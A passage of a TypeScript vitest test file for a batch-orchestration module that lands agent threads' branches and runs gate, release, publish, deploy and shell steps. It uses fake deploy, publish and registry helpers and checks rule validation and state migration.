import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { setSeatCheck } from './reviews/seats'
import { REVIEW_SEAT_REFUSAL } from './orchestration'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { afterAll, afterEach, describe, expect, it, vi } from 'vitest'
import { BOARD_WATCH_MS, type BatchBoard, type BatchPushState, type BatchState } from '@shared/contract-batch'
import type { DeployStatus, HostLogPush } from '@shared/contract-host'
import type { AgentEvent, EventRow, SessionMeta } from '@shared/events'
import { MacCannotSign, PublishWaits, MacWentOffline } from '@shared/contract-publish'
import type { ReleaseState } from '@shared/releaseFeed'
import { setPlainFolders } from './plainFolder'
import { Batches, RELEASE_NOTES_MAX, batchTally, canLand, farFacts, withPointer, boundNotes, freshRow, handleBatch, releaseOutcome, releaseReach, releaseTag, spawnShellStep, type BatchesDeps, type PublishRun } from './batch'
import { BoardDigests, type BoardPush } from './boardDigest'
import { BoardWatch } from './boardWatch'
import { FocusSet } from './focus'
import { GateQueue, lineOf } from './gateQueue'
import { PeerDeploy } from './remote/peerDeploy'
import { runGateStep, type GateRunOptions, type GateRunResult } from './gateRun'
import { MergeReviews, type Landed } from './mergeReview'
import { setLinkSource } from './work/scope'
import { MergeRefusal as MergeRefusalFor, ShuttingDown as ShuttingDownFor, branchOf as realBranchOf, fetchFastForward as realFetch, missingFrom as realMissing, revParse as realRevParse, treeAt as realTreeAt } from './mergeBranch'
import { execFileSync } from 'node:child_process'
import { MasterRules } from './masterRules'
import { passOf, passThread } from '@shared/batchPass'
import { patchStanding as applyPatch, type EffectiveRules, type StandingPatch } from '@shared/standingRules'

const meta = (id: string, patch: Partial<SessionMeta> = {}): SessionMeta =>
  ({ id, parentId: null, archived: false, createdAt: 1, status: 'idle', title: `T ${id}`, projectId: 'p1', threadType: 'implementation', ...patch }) as SessionMeta

/** Step specs by kind, the default names. */
const S = {
  land: { id: 'land', name: 'Land', kind: 'land' } as const,
  gate: { id: 'gate', name: 'Gate', kind: 'gate' } as const,
  release: { id: 'release', name: 'Release', kind: 'release' } as const,
  publish: { id: 'publish', name: 'Publish', kind: 'publish' } as const,
  deploy: { id: 'deploy', name: 'Deploy', kind: 'deploy' } as const
}
const FIVE = [S.land, S.gate, S.release, S.publish, S.deploy]

/** A fake deploy trigger: the files as a status, the log as pushes. */
function fakeDeploy() {
  let status: DeployStatus = { job: 'deploy', phase: 'idle', target: null, startedAt: null, finishedAt: null, exit: null, stoppable: false, installed: true, installHint: '', version: '1.0.1' }
  const subs = new Map<number, (push: HostLogPush) => void>()
  const requested: string[] = []
  let refuse: string | null = null
  const emit = (push: HostLogPush): void => {
    for (const s of subs.values()) s(push)
  }
  return {
    requested,
    refuse: (why: string | null) => (refuse = why),
    deploy: async (ref: string, id?: string) => {
      if (refuse) throw new Error(refuse)
      requested.push(ref)
      status = { ...status, phase: 'pending', target: ref, startedAt: 1, exit: null, ...(id ? { id } : {}) }
      return status
    },
    /** a push of any status (another deploy's, an older one's) */
    emit: (s: Partial<DeployStatus>) => {
      status = { ...status, ...s }
      emit({ push: 'host-log', job: 'deploy', status })
    },
    status: () => status,
    subscribe: (connection: number, send: (push: HostLogPush) => void) => {
      subs.set(connection, send)
      return () => void subs.delete(connection)
    },
    /** the runner writes a line */
    line: (text: string) => {
      status = { ...status, phase: 'running' }
      emit({ push: 'host-log', job: 'deploy', append: `${text}\n`, status })
    },
    /** the runner writes the exit file */
    exit: (code: number) => {
      status = { ...status, phase: 'done', finishedAt: 2, exit: code }
      emit({ push: 'host-log', job: 'deploy', status })
    },
    /** the files as a fresh process finds them */
    set: (s: Partial<DeployStatus>) => (status = { ...status, ...s })
  }
}

/** A fake Mac publish: lines fed by hand, the outcome resolved by hand. `waitFor` makes the Mac unreachable (the
 *  step waits); `macBack` links it again and tells the listeners, as a peer's registration does. */
function fakePublish() {
  const calls: { sessionId: string; args: { sha: string; branch: string; version: string; notes: string } }[] = []
  let feed: ((line: string) => void) | null = null
  let settle: { resolve: (r: PublishRun) => void; reject: (e: Error) => void } | null = null
  let mac: string | (() => never) = 'env_mac'
  const stops: string[] = []
  const listeners = new Set<() => void>()
  return {
    calls,
    stops,
    noMac: () => {
      mac = () => {
        throw new Error('no Mac paired')
      }
    },
    waitFor: (name: string, why: string) => {
      mac = () => {
        throw new PublishWaits(name, why)
      }
    },
    macBack: () => {
      mac = 'env_mac'
      for (const l of listeners) l()
    },
    line: (l: string) => feed?.(l),
    finish: (r: PublishRun) => settle?.resolve(r),
    fail: (why: string | Error) => settle?.reject(typeof why === 'string' ? new Error(why) : why),
    resolveMac: (_sessionId: string) => (typeof mac === 'string' ? mac : mac()),
    onMacs: (listener: () => void) => {
      listeners.add(listener)
      return () => void listeners.delete(listener)
    },
    start: (sessionId: string, args: { sha: string; branch: string; version: string; notes: string }, onLine: (line: string) => void) => {
      calls.push({ sessionId, args })
      feed = onLine
      const done = new Promise<PublishRun>((resolve, reject) => (settle = { resolve, reject }))
      return { done, stop: async () => void stops.push(sessionId) }
    }
  }
}

/** A stand-in for the feed (shared/releaseFeed.ts `releaseState`): what each read finds, changed by hand. */
function fakeFeed(start: Partial<Omit<ReleaseState, 'version'>> = {}) {
  const now: Omit<ReleaseState, 'version'> = { feed: '1.0.276', mac: 'absent', windows: 'absent', ...start }
  const reads: string[] = []
  return {
    reads,
    set: (patch: Partial<Omit<ReleaseState, 'version'>>) => Object.assign(now, patch),
    live: (version = '1.0.277', windows: ReleaseState['windows'] = 'live') => Object.assign(now, { feed: version, mac: 'live', windows }),
    releaseState: async (version: string): Promise<ReleaseState> => {
      reads.push(version)
      return { version, ...now }
    }
  }
}

/** A registry of a master `m` with children a, b (and a sub of a); a store of a map. */
function world(opts: { master?: string | null; branch?: string | null; children?: SessionMeta[] } = {}) {
  const sessions = new Map<string, SessionMeta>(
    (
      opts.children ?? [
        meta('m'),
        meta('b', { masterId: 'm', createdAt: 3, status: 'queued' }),
        meta('a', { masterId: 'm', createdAt: 2 }),
        meta('sub', { masterId: 'm', parentId: 'a', createdAt: 4 }),
        meta('other', { masterId: 'n' })
      ]
    ).map((s) => [s.id, s])
  )
  if (!sessions.has('m')) sessions.set('m', meta('m'))
  // The pin lives on the thread: 'm' unless the world names another master (or none).
  const pinned = opts.master === undefined ? 'm' : opts.master
  if (pinned && sessions.has(pinned)) sessions.set(pinned, { ...sessions.get(pinned)!, isMaster: true })
  const rows: Record<string, AgentEvent[]> = {}
  const batchCalls: { action: string; ids: string[]; cleanup?: boolean }[] = []
  const reports: { to: string; status: string; text: string }[] = []
  const settleIds: string[] = []
  /** the sender id each report went under (what the transcript shows) */
  const agentIds: string[] = []
  /** masters marked unread: a batch outcome is news */
  const marks: string[] = []
  const settings = new Map<string, string>()
  const metaListeners = new Set<(s: SessionMeta) => void>()
  const spoke = new Set<string>(['a', 'b', 'r'])
  /** when each thread last moved (lastActivityAt); unset reads as the world's start */
  const activity = new Map<string, number>()
  const registry: BatchesDeps['registry'] = {
    lastActivityAt: (id) => activity.get(id) ?? 1000,
    batchChildren: (masterId) =>
      [...sessions.values()].filter((s) => !s.archived && !s.parentId && s.masterId === masterId).sort((a, b) => a.createdAt - b.createdAt),
    get: (id) => sessions.get(id) ?? null,
    getProject: () => ({ id: 'p1', workspaceId: 'w1', name: 'p', mode: 'local', branch: 'master', cwd: '/repo', archived: false, createdAt: 1 }),
    append: (id, e) => void (rows[id] ??= []).push(e),
    hasCompletedTurn: (id) => spoke.has(id),
    setArchived: async (id, archived) => {
      const s = sessions.get(id)
      if (s) sessions.set(id, { ...s, archived })
    },
    // As the registry parks them: one settle an agent, a newer one in the place of the one still parked.
    deliverAgentReport: (to, r) => {
      const key = r.settle ? `${to}\0${r.settleKey ?? r.agentId}` : ''
      const at = key ? settleIds.indexOf(key) : -1
      if (at >= 0) reports[at] = { to, status: r.status, text: r.text }
      else {
        reports.push({ to, status: r.status, text: r.text })
        settleIds.push(key)
      }
      agentIds.push(r.agentId)
    },
    markUnread: (ids) => void marks.push(...ids),
    onMeta: (l) => {
      metaListeners.add(l)
      return () => metaListeners.delete(l)
    },
    onRemoved: () => () => {},
    setBatchMembership: (id, masterId) => {
      const s = sessions.get(id)!
      sessions.set(id, { ...s, masterId, startedBy: s.startedBy ?? masterId })
    },
    // The optional third argument is the proof's ear: the engine's own type takes none (a batch archive never
    // deletes anything, I R15), so a recorded `cleanup` key fails the cells below.
    batch: async (action, ids, options?: { cleanup?: boolean }) => {
      batchCalls.push({ action, ids: [...ids], ...(options?.cleanup !== undefined ? { cleanup: options.cleanup } : {}) })
      for (const id of ids) {
        const s = sessions.get(id)
        if (!s) continue
        sessions.set(id, action === 'archive' ? { ...s, archived: true } : { ...s, status: 'stopped' })
      }
      return { attempted: [...ids], succeeded: [...ids], failed: [] }
    }
  }
  const store = {
    getSetting: (k: string) => settings.get(k) ?? null,
    setSetting: (k: string, v: string | null) => void (v === null ? settings.delete(k) : settings.set(k, v)),
    settingsWithPrefix: (p: string) => new Map([...settings].filter(([k]) => k.startsWith(p)))
  }
  const runs: GateRunOptions[] = []
  let outcome: (o: GateRunOptions) => Partial<GateRunResult> = () => ({})
  const runGate = async (o: GateRunOptions): Promise<GateRunResult> => {
    runs.push(o)
    const own = outcome(o)
    const log =
      own.log ??
      (o.step === 'gate'
        ? 'gate: commit tier, 3 steps: typecheck, vitest, build\n› typecheck\n✓ typecheck 12s passed\n› vitest\n✓ vitest 40s passed\n› build\n✓ build 20s passed'
        : `pushed master at ${o.expect ?? 'c0ffee0000000000000000000000000000000000'} and release-277 to origin\nreleased v277 (tag release-277, package.json 1.0.277) — publish it with: bun run release:publish`)
    for (const line of log.split('\n')) o.onLine?.(line)
    return { ok: true, log, ms: 72_000, exitCode: 0, ...own }
  }
  const merges: { cwd: string; branch: string; target: string; push: boolean }[] = []
  let refuseMerge: string | null = null
  // As the real one: the caller's check before the first write (`beforeMove`), then the move.
  const merge = async (cwd: string, branch: string, target: string, push: boolean, _at?: string, beforeMove?: () => Promise<void>) => {
    if (refuseMerge) throw new Error(refuseMerge)
    await beforeMove?.()
    merges.push({ cwd, branch, target, push })
    return { sha: 'abcdef1234567890', merged: branch !== target, pushed: push }
  }
  const pushes: BatchState[] = []
  const deltas: BatchPushState[] = []
  const deploy = fakeDeploy()
  const publish = fakePublish()
  const announced: string[] = []
  let now = 1000
  const make = (extra: Partial<BatchesDeps> = {}) => {
    const b = new Batches({
      registry,
      store,
      runGate,
      queue: new GateQueue(),
      branchOf: async () => (opts.branch === undefined ? 'master' : opts.branch),
      revParse: async () => 'c0ffee0000000000000000000000000000000000',
      missingFrom: async () => [],
      merge,
      deploy,
      publish,
      announce: (v) => announced.push(v),
      now: () => now,
      pushEveryMs: 250,
      ...extra
    })
    b.onChange((s, p) => {
      pushes.push(s)
      deltas.push(p)
    })
    return b
  }
  const landed = (id: string, branch = `br-${id}`, subjects = [`${id}: did it`]): Landed => ({
    session: sessions.get(id)!,
    branch,
    target: 'master',
    sha: 'abc',
    subjects
  })
  const set = (id: string, patch: Partial<SessionMeta>): void => {
    const s = { ...sessions.get(id)!, ...patch }
    sessions.set(id, s)
    for (const l of metaListeners) l(s)
  }
  return {
    registry,
    store,
    sessions,
    rows,
    reports,
    marks,
    batchCalls,
    runs,
    merges,
    pushes,
    deltas,
    deploy,
    publish,
    announced,
    make,
    landed,
    set,
    activity,
    tick: (ms: number) => (now += ms),
    refuseMerge: (why: string | null) => (refuseMerge = why),
    setOutcome: (f: typeof outcome) => (outcome = f),
    /** the default gate runner, which records each run: a test that wraps it keeps the record */
    runGate,
    /** each report's settle key ('' when not a settle) */
    settleIds,
    agentIds
  }
}

const steps = (s: BatchState) => Object.fromEntries(s.steps.map((x) => [x.id, [x.status, x.detail]]))
const flush = () => new Promise((r) => setTimeout(r, 0))
/** Poll until `cond` holds, a few seconds at most. */
const until = async (cond: () => boolean, ms = 5000): Promise<void> => {
  const end = Date.now() + ms
  while (!cond()) {
    if (Date.now() > end) throw new Error('timed out')
    await new Promise((r) => setTimeout(r, 5))
  }
}
/** A real shell for the shell steps: /bin/sh, so the test never sources a login profile. */
const sh: BatchesDeps['shell'] = (run, cwd, onLine) => spawnShellStep(run, cwd, onLine, '/bin/sh')
/** A shell step spec; the cwd is a real directory (the world's /repo is not one) unless the test says otherwise. */
const shell = (id: string, run: string, extra: Partial<{ name: string; cwd: string | null; when: 'all-done' | 'each-landing' }> = {}) =>
  ({ id, name: extra.name ?? id[0].toUpperCase() + id.slice(1), kind: 'shell' as const, run, ...(extra.cwd === null ? {} : { cwd: extra.cwd ?? tmpdir() }), ...(extra.when ? { when: extra.when } : {}) })

describe('Batches: the rows and the rules', () => {
  it("an untouched batch is empty with the master's roots pending, oldest first", () => {
    const w = world()
    const b = w.make()
    const state = b.get('m')
    expect(state.rules).toEqual({ land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' })
    expect(state.steps.map((s) => [s.id, s.kind, s.status, s.log])).toEqual([
      ['land', 'land', 'pending', []],
      ['gate', 'gate', 'pending', []],
      ['release', 'release', 'pending', []]
    ])
    expect(state).toMatchObject({ landed: [], pending: ['a', 'b'], held: [], blocked: null, finishedAt: null })
    expect(w.pushes).toEqual([])
  })

  it('the start-again rule is set by minutes and turned off by null, and runs no end again (startAgain.ts)', () => {
    const w = world()
    const b = w.make()
    const master = w.sessions.get('m')!
    const armed = (): boolean => JSON.parse(w.store.getSetting('batch:m')!).armed
    b.rulesTool(master, { summary: 'x' })
    w.store.setSetting('batch:m', JSON.stringify({ ...JSON.parse(w.store.getSetting('batch:m')!), armed: false }))
    const b2 = w.make()
    expect(b2.rulesTool(master, { startAgainAfter: 30 })).toBe('A thread whose computer stays offline 30 min is started again elsewhere by the app, as restart_elsewhere does; you are told each time. State them to the person.')
    expect(b2.rules('m').startAgainAfter).toBe(30)
    expect(armed()).toBe(false)
    expect(b2.rulesTool(master, { startAgainAfter: 5 })).toMatch(/^refused: startAgainAfter/)
    expect(b2.rulesTool(master, { startAgainAfter: null })).toBe('Threads are started again elsewhere only by you or him. State them to the person.')
    expect(b2.rules('m').startAgainAfter).toBeUndefined()
    expect(armed()).toBe(false)
    expect(b2.rulesTool(w.sessions.get('a')!, { startAgainAfter: 30 })).toMatch(/^refused: batch_rules is for a master thread/)
  })

  it('setRules merges a patch, validates it, pushes, and the tool answers the line; a non-master is refused', () => {
    const w = world()
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · Gate · Release · then notify.')
    const answer = b.rulesTool(master, { land: 'all-at-once', steps: [S.land, S.gate, S.release, { ...S.deploy, name: 'Deploy to the box' }], summary: 'Land all, gate, release, deploy' })
    expect(answer).toMatch(/^Rules set: land all at once · Gate · Release · Deploy to the box · then notify — "Land all, gate, release, deploy"\. The app runs the steps when every thread of the batch is done \(2 now\)/)
    expect(b.rules('m')).toMatchObject({ land: 'all-at-once', steps: [S.land, S.gate, S.release, { ...S.deploy, name: 'Deploy to the box' }] })
    expect(w.pushes.at(-1)?.rules.land).toBe('all-at-once')
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land', 'gate', 'release', 'deploy'])
    expect(b.rulesTool(master, { land: 'moon' as never })).toMatch(/^refused: land/)
    // The list's own rules: unique ids, one per built-in kind, run on shell steps alone, a land step added at the front.
    expect(b.rulesTool(master, { steps: [S.gate, { ...S.gate, id: 'gate2' }] })).toBe('refused: two gate steps; one per built-in kind')
    expect(b.rulesTool(master, { steps: [S.gate, { id: 'gate', name: 'Smoke', kind: 'shell', run: 'true' }] })).toBe('refused: step id "gate" is used twice')
    expect(b.rulesTool(master, { steps: [{ id: 'smoke', name: 'Smoke', kind: 'shell' }] })).toBe('refused: shell step "smoke" has no run')
    expect(b.rulesTool(master, { steps: [{ ...S.gate, run: 'x' }] })).toBe('refused: step "gate" is gate, which takes no run')
    expect(b.rulesTool(master, { steps: [{ id: 'bad id', name: 'x', kind: 'shell', run: 'true' }] })).toMatch(/^refused: step id "bad id"/)
    expect(b.rulesTool(master, { steps: [{ id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })).toMatch(/^Rules set: land all at once · Smoke · then notify/)
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land', 'smoke'])
    expect(b.rulesTool(w.sessions.get('a')!, { then: 'notify' })).toMatch(/^refused: batch_rules is for a master thread/)
    // A new instance reads them back.
    expect(w.make().rules('m').summary).toBe('Land all, gate, release, deploy')
  })

  it('batch_rules keeps the standing rules in words, says back what it set, and sets nothing when a field is refused', () => {
    const w = world()
    const rules = new MasterRules({
      getSession: (id) => w.sessions.get(id) ?? null,
      getSetting: (k) => w.store.getSetting(k),
      setSetting: (k, v) => w.store.setSetting(k, v),
      batchChildren: (id) => w.registry.batchChildren(id),
      hasUserText: () => true,
      live: () => [],
      childrenOf: () => [],
      whisperLive: async () => false
    })
    const patchStanding = (id: string, patch: StandingPatch): EffectiveRules => {
      const own = applyPatch(w.sessions.get(id)!.threadRules?.standing, patch, rules.inheritedBy(id))
      rules.change(id, () => w.sessions.set(id, { ...w.sessions.get(id)!, threadRules: own ? { standing: own } : null }))
      return rules.effectiveOf(id)
    }
    const b = w.make({ registry: { ...w.registry, masterRules: rules, patchStanding }, checkPick: (pick) => (pick.model === 'nope' ? 'no provider serves model "nope"' : null) })
    const master = (): SessionMeta => w.sessions.get('m')!
    // Read: the steps, then the standing rules as they stand (the defaults).
    expect(b.rulesTool(master())).toBe('Rules: land as they finish · Gate · Release · then notify. Standing rules: no model recipe · review Opus 9 and Sol 8, 2 rounds · touched tests · asks nothing.')
    // "Fable plans, Opus builds", "council to 9 and 8, two rounds", and a line of his own.
    const answer = b.rulesTool(master(), {
      standing: {
        recipe: { planner: { model: 'claude-fable-5-2', reasoning: 'high', context1m: true }, implementer: { model: 'claude-opus-5-5', reasoning: 'high', context1m: true } },
        review: { opus: 9, sol: 8, rounds: 2 },
        lines: ['Skip Muse in council.']
      }
    })
    expect(answer).toBe(
      'Standing rules set: planner Fable 5.2 High 1M, implementer Opus 5.5 High 1M · review Opus 9 and Sol 8, 2 rounds · touched tests · asks nothing · 1 line ("Skip Muse in council."). Every new thread of the batch reads them in its first message; the 2 already in it hear what changed at their next turn. app_start_thread fills a call that names no model from the recipe. Do not copy them into a brief. State them to the person.'
    )
    expect(master().threadRules?.standing).toEqual({
      recipe: { planner: { model: 'claude-fable-5-2', reasoning: 'high', context1m: true }, implementer: { model: 'claude-opus-5-5', reasoning: 'high', context1m: true } },
      review: { opus: 9, sol: 8, rounds: 2 },
      lines: ['Skip Muse in council.']
    })
    // The threads already in the batch owe the change.
    expect(rules.catchUp('a')).toContain('- Skip Muse in council.')
    // One part of the bar alone keeps the others; null puts a rule back.
    expect(b.rulesTool(master(), { standing: { review: { rounds: 3 }, lines: null } })).toMatch(/^Standing rules set: .* review Opus 9 and Sol 8, 3 rounds · touched tests · asks nothing\. Every/)
    // Steps and standing rules in one call.
    const both = b.rulesTool(master(), { then: 'archive-children', standing: { tests: 'suite', ask: 'interview' } })
    expect(both).toMatch(/^Rules set: .*then archive the children\. The app runs the steps .* Standing rules set: .*the whole suite · may ask\./)
    // A refused field sets nothing: not the steps, not the rules.
    expect(b.rulesTool(master(), { then: 'notify', standing: { recipe: { research: { model: 'nope' } } } })).toBe('refused: standing.recipe.research: no provider serves model "nope"')
    expect(b.rulesTool(master(), { then: 'notify', standing: { review: { opus: 12 } } })).toMatch(/^refused: standing\.review\.opus/)
    expect(b.rules('m').then).toBe('archive-children')
    expect(rules.effectiveOf('m').recipe.research).toBeUndefined()
    // A thread that is not a master sets none.
    expect(b.rulesTool(w.sessions.get('a')!, { standing: { tests: 'suite' } })).toMatch(/^refused: batch_rules is for a master thread/)
  })

  it('handleBatch: batch.get, batch.children, batch.setRules (partial) and batch.stopStep', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    const get = await handleBatch({ id: '1', method: 'batch.get', params: { masterId: 'm' } } as never, b, w.registry)
    expect(get.handled && (get.result as BatchState).landed).toEqual(['a'])
    const children = await handleBatch({ id: '2', method: 'batch.children', params: { masterId: 'm' } } as never, b, w.registry)
    expect(children.handled && (children.result as { children: SessionMeta[] }).children.map((s) => s.id)).toEqual(['a', 'b'])
    const set = await handleBatch({ id: '3', method: 'batch.setRules', params: { masterId: 'm', rules: { then: 'archive-children' } } } as never, b, w.registry)
    expect(set.handled && (set.result as BatchState).rules).toMatchObject({ then: 'archive-children', steps: [S.land, S.gate, S.release] })
    const stop = await handleBatch({ id: '4', method: 'batch.stopStep', params: { masterId: 'm', stepId: 'gate' } } as never, b, w.registry)
    expect(stop.handled && stop.result).toEqual({ stopped: false })
    expect(await handleBatch({ id: '5', method: 'session.list', params: {} } as never, b, w.registry)).toEqual({ handled: false })
  })

  it("a child's meta change reviews its batch through the registry's index by master alone", async () => {
    const w = world()
    const b = w.make()
    b.attach()
    const asked: string[] = []
    const own = w.registry.batchChildren
    w.registry.batchChildren = (masterId) => {
      asked.push(masterId)
      return own(masterId)
    }
    w.set('a', { status: 'running' })
    w.set('other', { status: 'running' })
    await Promise.resolve()
    await Promise.resolve()
    expect(asked.length).toBeGreaterThan(0)
    expect(new Set(asked)).toEqual(new Set(['m']))
  })

  it('a row from before the telemetry reads back: done is passed, a missing log is empty', () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', steps: [{ id: 'land', status: 'done', detail: '2 of 2 landed', at: 5 }, { id: 'gate', status: 'running', detail: '', at: 6 }], landed: ['a'] })
    )
    const state = w.make().get('m')
    expect(steps(state).land).toEqual(['passed', '2 of 2 landed'])
    expect(steps(state).gate).toEqual(['running', ''])
    expect(state.steps.every((s) => Array.isArray(s.log))).toBe(true)
    expect(state.steps.map((s) => s.id)).toEqual(['land', 'gate', 'release'])
  })

  it("a row from the fixed-five days reads its booleans as a steps list, keeping each step's telemetry", () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'all-at-once', gate: false, release: true, publish: true, deploy: 'box', then: 'archive-children' },
        steps: [{ id: 'land', status: 'passed', detail: '2 of 2 landed', at: 5, log: ['x landed'] }, { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 6, log: [] }],
        landed: ['a']
      })
    )
    const state = w.make().get('m')
    expect(state.rules).toEqual({ land: 'all-at-once', steps: [S.land, S.release, S.publish, S.deploy], then: 'archive-children' })
    expect(state.steps.map((s) => [s.id, s.status, s.detail])).toEqual([
      ['land', 'passed', '2 of 2 landed'],
      ['release', 'passed', 'release-9 tagged'],
      ['publish', 'pending', ''],
      ['deploy', 'pending', '']
    ])
  })

  it('a new steps list keeps the telemetry of a step whose id and kind stay, renames it, and drops the rest', () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    expect(steps(b.get('m')).land[0]).toBe('running')
    b.setRules('m', { steps: [{ ...S.gate, name: 'Check' }, { id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })
    const state = b.get('m')
    expect(state.steps.map((s) => [s.id, s.name, s.status])).toEqual([
      ['land', 'Land', 'running'],
      ['gate', 'Check', 'pending'],
      ['smoke', 'Smoke', 'pending']
    ])
    expect(state.steps[0].log).toEqual(['br-a landed'])
  })
})

describe("Batches: what a watching master's line costs (reasonOf)", () => {
  /** The world with a counter on each read of the registry, and `rowOf` as the registry gives it (the stored row). */
  const counted = () => {
    const w = world()
    const reads = { get: [] as string[], listed: 0, rowOf: [] as string[] }
    const { get, batchChildren } = w.registry
    w.registry.get = (id) => (reads.get.push(id), get(id))
    w.registry.batchChildren = (masterId) => (reads.listed++, batchChildren(masterId))
    w.registry.rowOf = (id) => (reads.rowOf.push(id), w.sessions.get(id) ?? null)
    const clear = (): void => {
      reads.get.length = reads.rowOf.length = reads.listed = 0
    }
    return { w, reads, clear }
  }

  it('says the block and the running step `get` says, and lists no thread of the batch while none blocks', async () => {
    const { w, reads, clear } = counted()
    const b = w.make()
    b.get('m')
    clear()
    expect(b.reasonOf('m')).toEqual({ blocked: null, running: null })
    // Nothing blocks and nothing runs: no thread is listed and none is decorated; the master's stored row is all it reads.
    expect(reads).toEqual({ get: [], listed: 0, rowOf: ['m'] })

    // A step that runs is named as `get` names it, with when it began.
    let release: (r: Partial<GateRunResult>) => void = () => {}
    w.setOutcome(() => ({}))
    const held = new Promise<Partial<GateRunResult>>((r) => (release = r))
    const b2 = w.make({ runGate: async (o) => ({ ok: true, log: '', ms: 1, exitCode: 0, ...(await held), ...(o ? {} : {}) }) })
    b2.landed(w.landed('a'))
    w.set('b', { status: 'idle' })
    void b2.review('m')
    await until(() => b2.get('m').steps.some((x) => x.status === 'running' && x.kind !== 'land'))
    const running = b2.get('m').steps.find((x) => x.status === 'running')!
    clear()
    expect(b2.reasonOf('m')).toEqual({ blocked: null, running: { name: running.name, ...(running.startedAt ? { startedAt: running.startedAt } : {}) } })
    expect(reads.listed).toBe(0)
    expect(reads.get).toEqual([])
    release({})
    await until(() => !b2.get('m').steps.some((x) => x.status === 'running'))
  })

  it('names the thread that blocks, as `get` and the members do', async () => {
    const { w } = counted()
    const b = w.make()
    b.landed(w.landed('a'))
    w.set('b', { status: 'error' })
    await b.review('m')
    expect(b.reasonOf('m')).toEqual({ blocked: b.get('m').blocked, who: 'T b', running: null })
    expect(b.reasonOf('m').blocked).toEqual({ sessionId: 'b', why: 'errored' })
  })

  it('a blocked batch names its thread from that thread alone: nothing is listed or decorated, however long it stays blocked', async () => {
    const { w, reads, clear } = counted()
    const b = w.make()
    b.landed(w.landed('a'))
    w.set('b', { status: 'error' })
    await b.review('m')
    clear()
    for (let i = 0; i < 5; i++) expect(b.reasonOf('m').who).toBe('T b')
    expect(reads.listed).toBe(0)
    expect(reads.get).toEqual([])
    expect(new Set(reads.rowOf)).toEqual(new Set(['m', 'b']))
  })

  it('names a blocked thread on another computer from its record, with nothing listed', async () => {
    const { w, reads, clear } = counted()
    const remote = fakeRemote([far('x1', { status: 'error' })])
    const b = w.make({ remote })
    w.set('b', { status: 'idle' })
    await b.review('m')
    const blocked = b.get('m').blocked
    expect(blocked?.sessionId).toBe(`${MACID}:x1`)
    clear()
    expect(b.reasonOf('m')).toEqual({ blocked, who: 'Far x1', running: null })
    expect(reads.listed).toBe(0)
    expect(reads.get).toEqual([])
  })

  it("reads its own master's stored row, never its decorated one: a row, an open check and a listing of masters ask `get` of no master", async () => {
    const { w, reads, clear } = counted()
    const b = w.make()
    b.get('m')
    clear()
    b.rules('m')
    b.open('m')
    b.openMasters()
    b.get('m')
    b.reasonOf('m')
    expect(reads.get.filter((id) => id === 'm')).toEqual([])
    expect(reads.rowOf).toContain('m')
  })

  it('without `rowOf` (an older registry) it reads as before', () => {
    const w = world()
    const b = w.make()
    expect(b.reasonOf('m')).toEqual({ blocked: null, running: null })
    expect(b.openMasters()).toEqual(b.open('m') ? ['m'] : [])
  })
})

describe('Batches: whether one batch is open (batchOpen)', () => {
  it('says of one id what `openMasters` says of it, for every kind of master, and lists that batch alone', () => {
    const master = (id: string, patch: Partial<SessionMeta> = {}) => meta(id, { isMaster: true, status: 'watching', ...patch })
    const w = world({
      master: null,
      children: [
        master('open'), meta('open1', { masterId: 'open', status: 'running' }),
        master('ended'), meta('ended1', { masterId: 'ended', status: 'done' }),
        master('step'), meta('step1', { masterId: 'step', status: 'done' }),
        master('archived', { archived: true }), meta('archived1', { masterId: 'archived', status: 'running' }),
        master('unloaded'), meta('unloaded1', { masterId: 'unloaded', status: 'running' }),
        meta('thread'), meta('thread1', { masterId: 'thread', status: 'running' }),
        master('sub', { masterId: 'open' }), meta('sub1', { masterId: 'sub', status: 'running' }),
        master('subEnded', { masterId: 'open' }), meta('subEnded1', { masterId: 'subEnded', status: 'done' }),
        master('empty')
      ]
    })
    const listed: string[] = []
    const { batchChildren } = w.registry
    w.registry.batchChildren = (id) => (listed.push(id), batchChildren(id))
    const b = w.make()
    for (const id of ['open', 'ended', 'step', 'archived', 'thread', 'sub', 'subEnded', 'empty', 'deleted']) b.get(id)
    const rows = (b as unknown as { rows: Map<string, { armed: boolean; steps: { status: string }[] }> }).rows
    for (const id of ['ended', 'step', 'subEnded']) rows.get(id)!.armed = false
    rows.get('step')!.steps[0].status = 'running'
    rows.delete('unloaded')
    const ids = [...w.sessions.keys(), 'deleted', 'nobody']
    expect(ids.filter((id) => b.batchOpen(id)).sort()).toEqual(['open', 'step', 'sub'])
    expect(b.openMasters().sort()).toEqual(['open', 'step', 'sub'])
    // Asking loaded nothing.
    expect(rows.has('unloaded')).toBe(false)
    for (const id of ['ended', 'step']) {
      listed.length = 0
      b.batchOpen(id)
      expect(new Set(listed)).toEqual(new Set([id]))
    }
  })
})

describe('Batches: what `open` reads', () => {
  const settled = (row: { armed: boolean; steps: { status: string }[] }, armed: boolean, step: string): void => {
    row.armed = armed
    for (const s of row.steps) s.status = 'passed'
    row.steps[0].status = step
  }

  it('is answered by the row where the row settles it, and by the threads only where it does not', () => {
    const w = world()
    const listed: string[] = []
    const { batchChildren } = w.registry
    w.registry.batchChildren = (id) => (listed.push(id), batchChildren(id))
    w.registry.hasBatchChildren = (id) => batchChildren(id).length > 0
    const b = w.make()
    b.get('m')
    const row = (b as unknown as { rows: Map<string, Parameters<typeof settled>[0]> }).rows.get('m')!
    for (const done of [false, true])
      for (const armed of [false, true])
        for (const step of ['pending', 'running', 'passed', 'failed']) {
          for (const id of ['a', 'b']) w.set(id, { status: done ? 'done' : 'running' })
          settled(row, armed, step)
          listed.length = 0
          expect(b.open('m'), `${done} ${armed} ${step}`).toBe(!done || armed || step === 'running')
